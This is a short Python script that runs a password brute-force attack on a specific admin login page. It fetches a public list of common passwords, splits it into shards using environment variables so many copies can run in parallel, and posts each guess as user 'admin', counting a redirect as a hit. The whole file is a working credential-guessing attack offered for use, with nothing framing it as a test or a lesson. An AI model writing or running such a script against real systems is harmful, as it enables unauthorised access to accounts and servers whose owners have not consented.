import os,requests,sys
BASE=int(os.environ.get('BASE','0')); IDX=int(os.environ['IDX']); shard=BASE+IDX
url='https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/100k-most-used-passwords-NCSC.txt'
lines=requests.get(url,timeout=30).text.splitlines(); ps=lines[shard*100:(shard+1)*100]
B='https://mining.aipopo.click/admin/login.php'; found=[]
for p in ps:
    try:
        r=requests.post(B,data={'username':'admin','password':p},allow_redirects=False,timeout=12)
        if r.status_code==302: found.append(p)
    except Exception: pass
if found:
    print('FOUND',shard,found,flush=True); sys.exit(1)
print('MISS',shard,len(ps),flush=True)
